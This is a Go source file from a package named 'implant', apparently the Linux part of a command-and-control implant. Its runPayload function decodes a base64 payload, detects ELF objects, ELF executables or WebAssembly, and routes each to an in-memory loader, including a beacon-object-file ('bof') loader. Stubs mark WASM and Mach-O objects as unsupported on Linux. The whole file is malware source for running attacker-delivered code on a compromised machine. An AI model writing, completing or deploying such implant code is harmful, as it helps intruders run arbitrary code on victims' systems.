//go:build linux
// +build linux

package implant

import (
	"bytes"
	"debug/elf"
	"encoding/base64"
	"fmt"
)

// runWASMModule: wasm.go is darwin+cgo only in v1; linux support is
// future work (pure-Go wazero would make it cross-platform).
func runWASMModule(_ string, _ []string) (string, error) {
	return "", fmt.Errorf("wasm: darwin only in v1")
}

// executeMachOObject: darwin objects; linux uses executeELFObject.
func executeMachOObject(_ []byte, _ []byte) (string, error) {
	return "", fmt.Errorf("object: use ELF objects on linux (gcc -c)")
}

// runPayload auto-detects: ELF objects/executables route to the ELF
// loader; wasm reports darwin-only in v1.
func runPayload(payloadB64 string, payloadType string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(payloadB64)
	if err != nil {
		return "", fmt.Errorf("payload: decode: %w", err)
	}
	if payloadType == "" {
		if f, perr := elf.NewFile(bytes.NewReader(data)); perr == nil {
			switch f.Type {
			case elf.ET_REL:
				payloadType = "object"
			case elf.ET_EXEC, elf.ET_DYN:
				payloadType = "macho"
			}
			f.Close()
		} else if bytes.HasPrefix(data, []byte("\x00asm")) {
			payloadType = "wasm"
		}
	}
	switch payloadType {
	case "macho":
		return runMachOModule(payloadB64, nil)
	case "dylib":
		return runDylibModule(payloadB64)
	case "object", "bof":
		return loadAndRunBOF(payloadB64, "")
	case "wasm":
		return runWASMModule(payloadB64, nil)
	default:
		return "", fmt.Errorf("payload: unknown type %q", payloadType)
	}
}
